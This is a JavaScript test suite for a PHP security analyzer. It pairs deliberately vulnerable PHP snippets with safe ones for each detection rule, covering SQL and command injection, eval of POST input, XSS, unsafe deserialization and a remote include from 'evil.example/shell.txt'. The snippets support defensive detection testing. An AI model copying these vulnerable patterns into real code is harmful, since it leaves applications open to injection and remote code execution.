/*
 * Copyright (c) 2026 DARK IBRAHIM. All rights reserved.
 * Project: SafePhone BD.
 * License: Proprietary - See LICENSE.
 * Unauthorized redistribution and commercial use are prohibited.
 */

// Phase 46 — PHP AST analyzer tests: every rule has a positive
// fixture and a safe (negative) fixture, plus parser coverage
// (PHP 7.4–8.3 syntax), Laravel/Symfony/WordPress context,
// Composer dependencies, taint, multi-file, malformed/large
// input, reports (incl. real PDF) and benchmark.
// Sample code is never executed.
import {
  analyzePhp, analyzePhpProject, analyzePhpDependencySpecs,
  parsePhp, PHP_RULES, phpReportSarif, phpReportCsv,
  phpReportHtml, phpReportJson, phpReportPdf, benchmarkPhp,
} from "./dist/php.js";
import { analyzeSource, analyzeProject, ANALYZER_REGISTRY }
  from "./dist/source.js";
import { builtinRuleCatalog } from "./dist/research.js";

let passed = 0, failed = 0;
function check(name, cond) {
  if (cond) { passed++; console.log(`OK   ${name}`); }
  else { failed++; console.log(`FAIL ${name}`); }
}
const ids = (r) => r.findings.map((f) => f.findingId);

/* [ruleId, vulnerableCode, safeCode, filename?] */
const FIXTURES = [
  ["SRC-001", `<?php $password = "supersecret123";`,
    `<?php $password = getenv("DB_PASSWORD");`],
  ["SRC-002", `<?php $k = "-----BEGIN PRIVATE KEY----- abc";`,
    `<?php $k = getenv("KEY");`],
  ["SRC-010", `<?php $id = $_GET['id']; $db->query("SELECT * FROM u WHERE id=$id");`,
    `<?php $stmt = $pdo->prepare("SELECT * FROM u WHERE id=?"); $stmt->execute([$id]);`],
  ["SRC-011", `<?php shell_exec("ls " . $_GET['dir']);`,
    `<?php shell_exec("ls -la");`],
  ["SRC-012", `<?php eval($_POST['code']);`,
    `<?php $data = json_decode($_POST['data'], true);`],
  ["SRC-013", `<?php $h = md5($data);`,
    `<?php $h = hash("sha256", $data);`],
  ["SRC-014", `<?php $obj = unserialize($_COOKIE['data']);`,
    `<?php $obj = unserialize($data, ["allowed_classes" => false]);`],
  ["SRC-015", `<?php echo $_GET['name'];`,
    `<?php echo htmlspecialchars($name, ENT_QUOTES, "UTF-8");`],
  ["SRC-016", `<?php move_uploaded_file($_FILES['f']['tmp_name'], "uploads/" . $_FILES['f']['name']);`,
    `<?php $ext = pathinfo($_FILES['f']['name'], PATHINFO_EXTENSION); if (in_array($ext, ["jpg","png"])) { move_uploaded_file($_FILES['f']['tmp_name'], "uploads/a.jpg"); }`],
  ["SRC-017", `<?php include $_GET['page'];`,
    `<?php include "header.php";`],
  ["SRC-018", `<?php $body = file_get_contents($_GET['url']);`,
    `<?php $body = file_get_contents("https://api.example.com/data");`],
  ["SRC-034", `<?php curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);`,
    `<?php curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);`],
  ["PHP-101", `<?php ldap_search($conn, "dc=x", "(uid=" . $_GET['u'] . ")");`,
    `<?php ldap_search($conn, "dc=x", "(uid=admin)");`],
  ["PHP-102", `<?php $xpath->query("//user[name='" . $_GET['n'] . "']");`,
    `<?php $xpath->query("//user[@id=1]");`],
  ["PHP-103", `<?php echo $twig->render($_GET['template']);`,
    `<?php echo $twig->render("home.twig", ["name" => $name]);`],
  ["PHP-104", `<?php header("X-Custom: " . $_GET['v']);`,
    `<?php header("X-Custom: fixed");`],
  ["PHP-105", `<?php header("Location: " . $_GET['next']);`,
    `<?php header("Location: /home");`],
  ["PHP-106", `<?php $id = $_POST['id']; $db->query("DELETE FROM u WHERE id=?");`,
    `<?php if (hash_equals($_SESSION['csrf'], $_POST['csrf'])) { $db->query("DELETE FROM u WHERE id=?"); }`],
  ["PHP-107", `<?php ini_set("session.cookie_httponly", "0");`,
    `<?php ini_set("session.cookie_httponly", "1");`],
  ["PHP-108", `<?php $hash = md5($password);`,
    `<?php $hash = password_hash($password, PASSWORD_DEFAULT);`],
  ["PHP-109", `<?php $claims = JWT::decode($token, null, ["none"]);`,
    `<?php $claims = JWT::decode($token, $key, ["HS256"]);`],
  ["PHP-110", `<?php if ($hash == $_POST['hash']) { grant(); }`,
    `<?php if (hash_equals($hash, $_POST['hash'])) { grant(); }`],
  ["PHP-111", `<?php $token = mt_rand();`,
    `<?php $token = bin2hex(random_bytes(32));`],
  ["PHP-112", `<?php $c = openssl_encrypt($data, "aes-256-cbc", "hardcodedkey1234", 0, "1234567890abcdef");`,
    `<?php $c = openssl_encrypt($data, "aes-256-gcm", getenv("KEY"), 0, random_bytes(12));`],
  ["PHP-113", `<?php $c = openssl_encrypt($data, "des-ecb", $key);`,
    `<?php $c = openssl_encrypt($data, "aes-256-gcm", $key, 0, $iv);`],
  ["PHP-114", `<?php setcookie("session", $id);`,
    `<?php setcookie("session", $id, ["secure" => true, "httponly" => true, "samesite" => "Lax"]);`],
  ["PHP-115", `<?php phpinfo();`,
    `<?php echo "ok";`],
  ["PHP-116", `<?php extract($_POST);`,
    `<?php $name = $_POST['name'];`],
  ["PHP-117", `<?php $name = $_GET['n']; $$name = "x";`,
    `<?php $map = ["a" => 1]; $value = $map[$key] ?? null;`],
  ["PHP-118", `<?php $f = create_function('$a', 'return $a;');`,
    `<?php $f = fn($a) => $a;`],
  ["PHP-119", `<?php chmod($file, 0777);`,
    `<?php chmod($file, 0600);`],
  ["PHP-120", `<?php $zip->extractTo($dest);`,
    `<?php $dest = basename($_GET['d']); $zip->extractTo("/var/app/" . $dest);`],
  ["PHP-121", `<?php readfile($_GET['f']);`,
    `<?php readfile("/var/app/manual.pdf");`],
  ["PHP-122", `<?php $body = file_get_contents("http://api.example.com/data");`,
    `<?php $body = file_get_contents("https://api.example.com/data");`],
  ["PHP-123", `<?php ini_set("display_errors", "1");`,
    `<?php ini_set("display_errors", "0");`],
  ["PHP-124", `<?php error_log("login password=" . $password);`,
    `<?php error_log("login started");`],
  ["PHP-125", `<?php $_SESSION['user_id'] = $id;`,
    `<?php session_regenerate_id(true); $_SESSION['user_id'] = $id;`],
  ["PHP-126", `<?php $obj = unserialize($data);`,
    `<?php $obj = unserialize($data, ["allowed_classes" => false]);`],
  ["PHP-127", `<?php include "https://evil.example/shell.txt";`,
    `<?php include "header.php";`],
  ["PHP-128", `<?php mkdir($dir, 0777);`,
    `<?php mkdir($dir, 0700);`],
  ["PHP-129", `<?php $xml = simplexml_load_string($data, "SimpleXMLElement", LIBXML_NOENT);`,
    `<?php $xml = simplexml_load_string($data, "SimpleXMLElement", LIBXML_NONET);`],
  ["PHP-130", `<?php header("Access-Control-Allow-Origin: *"); header("Access-Control-Allow-Credentials: true");`,
    `<?php header("Access-Control-Allow-Origin: https://app.example.com"); header("Access-Control-Allow-Credentials: true");`],
  // Laravel
  ["LV-201", `<?php Route::get('/admin/users', fn() => view('admin'));`,
    `<?php Route::get('/admin/users', fn() => view('admin'))->middleware('auth');`,
    "routes/web.php"],
  ["LV-202", `<?php use Illuminate\\Database\\Eloquent\\Model; class User extends Model { protected $guarded = []; }`,
    `<?php use Illuminate\\Database\\Eloquent\\Model; class User extends Model { protected $fillable = ['name']; }`],
  ["LV-203", `<?php use Illuminate\\Support\\Facades\\DB; DB::table('u')->whereRaw("id = " . $_GET['id']);`,
    `<?php use Illuminate\\Support\\Facades\\DB; DB::table('u')->whereRaw("id = ?", [$id]);`],
  ["LV-204", `{!! $name !!}`, `{{ $name }}`, "view.blade.php"],
  ["LV-205", `<?php use Illuminate\\Foundation\\Http\\Middleware\\VerifyCsrfToken; class VerifyCsrfToken { protected $except = ['webhook/*']; }`,
    `<?php use Illuminate\\Foundation\\Http\\Middleware\\VerifyCsrfToken; class VerifyCsrfToken { protected $except = []; }`],
  ["LV-206", `<?php use Illuminate\\Http\\Request; function store(Request $request) { $request->file('avatar')->store('avatars'); }`,
    `<?php use Illuminate\\Http\\Request; function store(Request $request) { $request->validate(['avatar' => 'image|mimes:jpg|max:2048']); $request->file('avatar')->store('avatars'); }`],
  ["LV-207", `APP_DEBUG=true`, `APP_DEBUG=false`, ".env"],
  ["LV-208", `APP_KEY=base64:abcdefghijklmnopqrstuvwxyz0123456789ABCDEFG=`,
    `APP_KEY=`, ".env"],
  ["LV-209", `<?php use Illuminate\\Support\\Facades\\Session; return ['secure' => false, 'http_only' => false];`,
    `<?php use Illuminate\\Support\\Facades\\Session; return ['secure' => true, 'http_only' => true];`,
    "config/session.php"],
  ["LV-210", `<?php use Illuminate\\Http\\Request; class UserController { public function destroy(Request $request) { $user->delete(); } }`,
    `<?php use Illuminate\\Http\\Request; class UserController { public function destroy(Request $request) { $this->authorize('delete', $user); $user->delete(); } }`],
  ["LV-211", `<?php Storage::disk('public')->put('private/passport.pdf', $data);`,
    `<?php Storage::disk('private')->put('private/passport.pdf', $data);`],
  ["LV-212", `<?php use Illuminate\\Http\\Request; function go(Request $request) { return redirect($_GET['next']); }`,
    `<?php use Illuminate\\Http\\Request; function go(Request $request) { return redirect('/home'); }`],
  // Symfony
  ["SF-213", `security:\n  access_control:\n    - { path: ^/admin, roles: PUBLIC_ACCESS }`,
    `security:\n  access_control:\n    - { path: ^/admin, roles: ROLE_ADMIN }`,
    "config/packages/security.yaml"],
  ["SF-214", `<?php class AdminController { #[Route('/admin')] public function admin() { return ok(); } }`,
    `<?php class AdminController { #[Route('/admin')] #[IsGranted('ROLE_ADMIN')] public function admin() { return ok(); } }`],
  ["SF-215", `<?php use Doctrine\\ORM\\EntityManagerInterface; function find($em) { return $em->createQuery("SELECT u FROM User u WHERE u.id = " . $_GET['id']); }`,
    `<?php use Doctrine\\ORM\\EntityManagerInterface; function find($em) { return $em->createQuery("SELECT u FROM User u WHERE u.id = :id")->setParameter('id', $id); }`],
  ["SF-216", `{{ name|raw }}`, `{{ name }}`, "page.html.twig"],
  ["SF-217", `framework:\n  csrf_protection: false`,
    `framework:\n  csrf_protection: true`, "config/packages/framework.yaml"],
  ["SF-218", `<?php use Symfony\\Component\\HttpFoundation\\File\\UploadedFile; function up($file) { $file->move($dir, $name); }`,
    `<?php use Symfony\\Component\\HttpFoundation\\File\\UploadedFile; function up($file) { $ext = $file->guessExtension(); $file->move($dir, $name); }`],
  ["SF-219", `APP_SECRET=abcdefghijklmnopqrstuvwxyz012345`,
    `APP_SECRET=`, ".env"],
  ["SF-220", `<?php use Symfony\\Component\\Serializer\\SerializerInterface; function load($serializer) { return $serializer->deserialize($_POST['data'], User::class, 'json'); }`,
    `<?php use Symfony\\Component\\Serializer\\SerializerInterface; function load($serializer) { return $serializer->deserialize($json, User::class, 'json'); }`],
  // WordPress
  ["WP-221", `<?php $wpdb->query("DELETE FROM t WHERE id = " . $_GET['id']);`,
    `<?php $wpdb->query($wpdb->prepare("DELETE FROM t WHERE id = %d", $id));`],
  ["WP-222", `<?php add_action('admin_post_save', 'save_handler'); function save_handler() { if (current_user_can('edit_posts')) { update_option('x', sanitize_text_field($_POST['x'])); } }`,
    `<?php add_action('admin_post_save', 'save_handler'); function save_handler() { check_admin_referer('save'); if (current_user_can('edit_posts')) { update_option('x', sanitize_text_field($_POST['x'])); } }`],
  ["WP-223", `<?php add_action('admin_post_save', 'save_handler'); function save_handler() { check_admin_referer('save'); update_option('x', sanitize_text_field($_POST['x'])); }`,
    `<?php add_action('admin_post_save', 'save_handler'); function save_handler() { check_admin_referer('save'); if (current_user_can('edit_posts')) { update_option('x', sanitize_text_field($_POST['x'])); } }`],
  ["WP-224", `<?php add_action('wp_ajax_nopriv_delete_item', 'delete_handler');`,
    `<?php add_action('wp_ajax_delete_item', 'delete_handler'); function delete_handler() { check_ajax_referer('del'); if (current_user_can('delete_posts')) { ok(); } }`],
  ["WP-225", `<?php register_rest_route('app/v1', '/users', ['permission_callback' => '__return_true']);`,
    `<?php register_rest_route('app/v1', '/users', ['permission_callback' => function () { return current_user_can('edit_users'); }]);`],
  ["WP-226", `<?php add_shortcode('hello', function ($atts) { echo $atts['name']; });`,
    `<?php add_shortcode('hello', function ($atts) { echo esc_html($atts['name']); });`],
  ["WP-227", `<?php /* Plugin Name: Test */ echo $_GET['name'];`,
    `<?php /* Plugin Name: Test */ echo esc_html($_GET['name']);`],
  ["WP-228", `<?php wp_handle_upload($_FILES['f'], ['test_form' => false]);`,
    `<?php check_admin_referer('up'); if (current_user_can('upload_files')) { wp_check_filetype_and_ext($_FILES['f']['tmp_name'], $_FILES['f']['name']); wp_handle_upload($_FILES['f'], ['test_form' => false]); }`],
  ["WP-229", `<?php define('DB_PASSWORD', 'supersecret123');`,
    `<?php define('DB_PASSWORD', getenv('DB_PASSWORD'));`, "wp-config.php"],
  ["WP-230", `<?php /* Plugin Name: Test */ update_option($_POST['key'], $_POST['value']);`,
    `<?php /* Plugin Name: Test */ check_admin_referer('save'); if (current_user_can('manage_options')) { update_option('fixed_key', sanitize_text_field($_POST['value'])); }`],
  ["WP-231", `<?php wp_redirect($_GET['next']);`,
    `<?php wp_safe_redirect('/home');`],
  ["WP-232", `<?php /* Plugin Name: Test */ echo '<a href="' . esc_html($url) . '">x</a>';`,
    `<?php /* Plugin Name: Test */ echo '<a href="' . esc_url($url) . '">x</a>';`],
];

for (const [ruleId, vuln, safe, filename] of FIXTURES) {
  const name = filename ?? "input.php";
  const v = analyzePhp(vuln, name);
  check(`${ruleId} positive`, ids(v).includes(ruleId));
  const s = analyzePhp(safe, name);
  check(`${ruleId} safe negative`, !ids(s).includes(ruleId));
}
check("registry: 80 rules, unique IDs",
  PHP_RULES.length === 80 &&
  new Set(PHP_RULES.map((r) => r.id)).size === 80);
check("registry: every fixture rule exists",
  FIXTURES.every(([id]) => PHP_RULES.some((r) => r.id === id)) &&
  FIXTURES.length === 74);

/* Composer dependency fixtures (PHP-301…306) */
const composerJson = (require, extra = "") => ({
  name: "composer.json",
  text: JSON.stringify({ require, ...(extra ? JSON.parse(extra) : {}) }),
});
const composerLock = (packages) => ({
  name: "composer.lock",
  text: JSON.stringify({ packages }),
});
const depIds = (files, options) =>
  analyzePhpDependencySpecs(files, options).specs.map((s) => s.ruleId);
check("PHP-301 positive: * constraint",
  depIds([composerJson({ "acme/pkg": "*" })]).includes("PHP-301"));
check("PHP-301 safe: caret constraint",
  !depIds([composerJson({ "acme/pkg": "^1.2" })]).includes("PHP-301"));
check("PHP-302 positive: dev-main",
  depIds([composerJson({ "acme/pkg": "dev-main" })]).includes("PHP-302"));
check("PHP-302 safe: bounded constraint",
  !depIds([composerJson({ "acme/pkg": "^1.2" })]).includes("PHP-302"));
const intel = [{ name: "acme/pkg", affected: "<1.2.3", id: "GHSA-test-0001",
  severity: "HIGH", source: "OSV (imported fixture)",
  updatedAt: "2026-12-23" }];
check("PHP-303 positive: imported intel match",
  depIds([composerLock([{ name: "acme/pkg", version: "v1.2.0",
    license: ["MIT"] }])], { intelEntries: intel }).includes("PHP-303"));
check("PHP-303 safe: fixed version / empty intel",
  !depIds([composerLock([{ name: "acme/pkg", version: "v1.2.4",
    license: ["MIT"] }])], { intelEntries: intel }).includes("PHP-303") &&
  !depIds([composerLock([{ name: "acme/pkg", version: "v1.2.0",
    license: ["MIT"] }])]).includes("PHP-303"));
check("PHP-304 positive: VCS repository",
  depIds([composerJson({ "acme/pkg": "^1.0" },
    JSON.stringify({ repositories: [{ type: "vcs",
      url: "https://github.com/acme/pkg" }] }))]).includes("PHP-304"));
check("PHP-304 safe: Packagist only",
  !depIds([composerJson({ "acme/pkg": "^1.0" })]).includes("PHP-304"));
check("PHP-305 positive: manifest package missing from lock",
  depIds([composerJson({ "acme/pkg": "^1.0" }),
    composerLock([{ name: "other/pkg", version: "v2.0.0",
      license: ["MIT"] }])]).includes("PHP-305"));
check("PHP-305 safe: lock matches manifest",
  !depIds([composerJson({ "acme/pkg": "^1.0" }),
    composerLock([{ name: "acme/pkg", version: "v1.0.0",
      license: ["MIT"] }])]).includes("PHP-305"));
check("PHP-306 positive: missing license metadata",
  depIds([composerLock([{ name: "acme/pkg", version: "v1.0.0" }])])
    .includes("PHP-306"));
check("PHP-306 safe: license present",
  !depIds([composerLock([{ name: "acme/pkg", version: "v1.0.0",
    license: ["MIT"] }])]).includes("PHP-306"));

/* parser: modern PHP syntax + mixed HTML */
const modern = `<?php
namespace App\\Service;
use Illuminate\\Http\\Request;
enum Suit: string { case Hearts = 'H'; case Spades = 'S'; }
readonly class Point {
  public function __construct(
    public int $x,
    private string|int $y,
    protected ?string $label = null,
  ) {}
  public function describe(): string {
    $fn = fn(int $a): int => $a * 2;
    $label = match ($this->x) { 1 => 'one', default => 'other' };
    $name = $this->owner?->getName();
    return $label . $fn(2);
  }
}
interface Repo { public function find(int $id): ?array; }
trait Logs { public function log(string $m): void {} }
class Service implements Repo {
  use Logs;
  #[Route('/admin', methods: ['GET'])]
  public function find(int $id): ?array { return null; }
}
$result = compute(name: 'x', count: 3);
$html = <<<HTML
<p>Hello {$name}</p>
HTML;
try { risky(); } catch (RuntimeException|LogicException $e) { handle($e); }
finally { cleanup(); }
?>`;
const modernUnit = parsePhp(modern, "modern.php");
check("parser: PHP 7.4-8.3 syntax, no diagnostics",
  modernUnit.diagnostics.length === 0 && modernUnit.declarations >= 5);
check("parser: namespace + imports tracked",
  modernUnit.namespace === "App\\Service" &&
  modernUnit.imports.some((i) => i.includes("Request")));
const mixed = analyzePhp(
  `<html><body><h1>Hi</h1><?= $_GET['name'] ?></body></html>`,
  "page.php");
check("parser: mixed HTML + short echo XSS",
  ids(mixed).includes("SRC-015"));
const malformed = analyzePhp(
  `<?php function broken( { $x = ; if (true) echo 1;`, "bad.php");
check("parser: malformed file recovers without crash",
  malformed.details.parseDiagnostics !== "none");
check("parser: frameworks detected",
  analyzePhp(`<?php Route::get('/x', fn() => view('x'));`, "routes/web.php")
    .details.frameworks.includes("Laravel") &&
  analyzePhp(`<?php add_action('init', 'boot');`, "plugin.php")
    .details.frameworks.includes("WordPress"));

/* taint: sanitizer + inter-file summary + evidence */
const sanitized = analyzePhp(
  `<?php $name = $_GET['n']; echo htmlspecialchars($name, ENT_QUOTES, 'UTF-8'); ` +
  `$id = intval($_GET['id']); $db->query("SELECT * FROM u WHERE id=" . $id);`,
  "app.php");
check("taint: htmlspecialchars/intval sanitizers respected",
  !ids(sanitized).includes("SRC-015") &&
  !ids(sanitized).includes("SRC-010"));
const crossFile = analyzePhpProject([
  { name: "helpers.php",
    text: `<?php function get_name() { return $_GET['n']; }` },
  { name: "app.php",
    text: `<?php shell_exec("ls " . get_name());` },
]);
check("taint: cross-file summary source->sink",
  ids(crossFile).includes("SRC-011"));
const taintEvidence = analyzePhp(
  `<?php $name = $_GET['n']; shell_exec("ls " . $name);`, "app.php");
check("taint: flow evidence recorded",
  taintEvidence.findings.some((f) =>
    f.explanation.en.includes("Taint flow:")));
check("secret evidence redacted",
  !JSON.stringify(analyzePhp(
    `<?php $password = "supersecret123";`, "app.php"))
    .includes("supersecret123") &&
  !JSON.stringify(analyzePhpProject([
    { name: ".env", text: "APP_KEY=base64:abcdefghijklmnopqrstuvwxyz0123456789ABCDEFG=\n" },
  ])).includes("abcdefghijklmnopqrstuvwxyz"));

/* secure + vulnerable sample projects */
const secureProject = analyzePhpProject([
  { name: "app.php", text: `<?php
$password = getenv("DB_PASSWORD");
$stmt = $pdo->prepare("SELECT * FROM u WHERE id=?");
$stmt->execute([$id]);
echo htmlspecialchars($name, ENT_QUOTES, "UTF-8");
$data = json_decode($_POST['data'], true);
$token = bin2hex(random_bytes(32));
` },
  { name: "composer.json",
    text: JSON.stringify({ require: { "acme/pkg": "^1.2" } }) },
  { name: "composer.lock",
    text: JSON.stringify({ packages: [{ name: "acme/pkg",
      version: "v1.2.4", license: ["MIT"] }] }) },
]);
check("secure sample project: 0 findings",
  secureProject.findings.length === 0);
const vulnProject = analyzePhpProject([
  { name: ".env", text: "APP_DEBUG=true\nAPP_KEY=base64:abcdefghijklmnopqrstuvwxyz0123456789ABCDEFG=\n" },
  { name: "routes/web.php",
    text: `<?php Route::get('/admin/users', fn() => view('admin'));` },
  { name: "plugin.php",
    text: `<?php add_action('wp_ajax_nopriv_delete_item', 'delete_handler'); $wpdb->query("DELETE FROM t WHERE id = " . $_GET['id']);` },
  { name: "vendor/acme/pkg/src/Evil.php",
    text: `<?php eval($_POST['x']);` },
]);
check("vulnerable sample project: env + route + WP flagged, vendor excluded",
  ["LV-207", "LV-208", "LV-201", "WP-224", "WP-221"]
    .every((id) => ids(vulnProject).includes(id)) &&
  !ids(vulnProject).includes("SRC-012"));

/* integration with unified engine */
const viaSource = analyzeSource(
  `<?php $id = $_GET['id']; $db->query("SELECT * FROM u WHERE id=$id"); echo $_GET['n'];`,
  "php", "a.php");
check("integration: analyzeSource php AST",
  ["SRC-010", "SRC-015"].every((id) => ids(viaSource).includes(id)) &&
  viaSource.details.phpRules === "80");
check("integration: registry php rule count + method",
  ANALYZER_REGISTRY.find((a) => a.languageId === "php").ruleCount === 80 &&
  ANALYZER_REGISTRY.find((a) => a.languageId === "php")
    .method.includes("Phase 46"));
check("integration: research catalog PHP family",
  builtinRuleCatalog().find((f) => f.family === "PHP")?.count === 80);
const viaProject = await analyzeProject([
  { name: "app.php", text: `<?php shell_exec("ls " . $_GET['d']);` },
  { name: "composer.json",
    text: JSON.stringify({ require: { "acme/pkg": "*" } }) },
], { mode: "deep" });
check("integration: analyzeProject php + composer",
  ids(viaProject).includes("SRC-011") &&
  ids(viaProject).includes("PHP-301") &&
  viaProject.details.phpFiles === "1");

/* reports */
const reportResult = analyzePhp(
  `<?php shell_exec("ls " . $_GET['d']);`, "app.php");
const sarif = JSON.parse(phpReportSarif(reportResult));
check("report: SARIF 2.1.0 structure",
  sarif.version === "2.1.0" &&
  sarif.runs[0].tool.driver.name.includes("PHP") &&
  sarif.runs[0].results[0].ruleId === "SRC-011" &&
  sarif.runs[0].results[0].locations[0].physicalLocation
    .region.startLine === 1);
check("report: CSV/HTML/JSON",
  phpReportCsv(reportResult).includes("SRC-011") &&
  phpReportHtml(reportResult).includes("Executive summary") &&
  JSON.parse(phpReportJson(reportResult)).analyzerVersion === "2.0.0");
const pdf = phpReportPdf(reportResult);
const pdfText = new TextDecoder().decode(pdf);
check("report: real PDF bytes with xref",
  pdfText.startsWith("%PDF-1.4") && pdfText.includes("%%EOF") &&
  pdfText.includes("startxref") && pdf.length > 500);

/* benchmark: 50 files + large file (measured, printed) */
const benchFiles = Array.from({ length: 50 }, (_, i) => ({
  name: `mod${i}.php`,
  text: "<?php\n" + Array.from({ length: 16 }, (_, j) =>
    `function handler_${i}_${j}($request) {\n` +
    `  $value = $_GET['q'];\n  return ['value' => $value];\n}`)
    .join("\n") + "\n",
}));
const bench = benchmarkPhp(benchFiles);
console.log(`BENCH 50 files/${bench.loc} LOC: ${bench.ms} ms, ` +
  `${bench.findings} findings`);
check("benchmark: 50-file project completes",
  bench.files === 50 && bench.ms > 0);
const large = benchmarkPhp([{
  name: "large.php",
  text: "<?php\n" + Array.from({ length: 1000 }, (_, i) =>
    `function f${i}($x) {\n  $y = $x + ${i};\n  return $y;\n}`)
    .join("\n") + "\n",
}]);
console.log(`BENCH large file/${large.loc} LOC: ${large.ms} ms`);
check("benchmark: large file completes", large.loc >= 3000);

console.log(`\nPhase 46 PHP: ${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
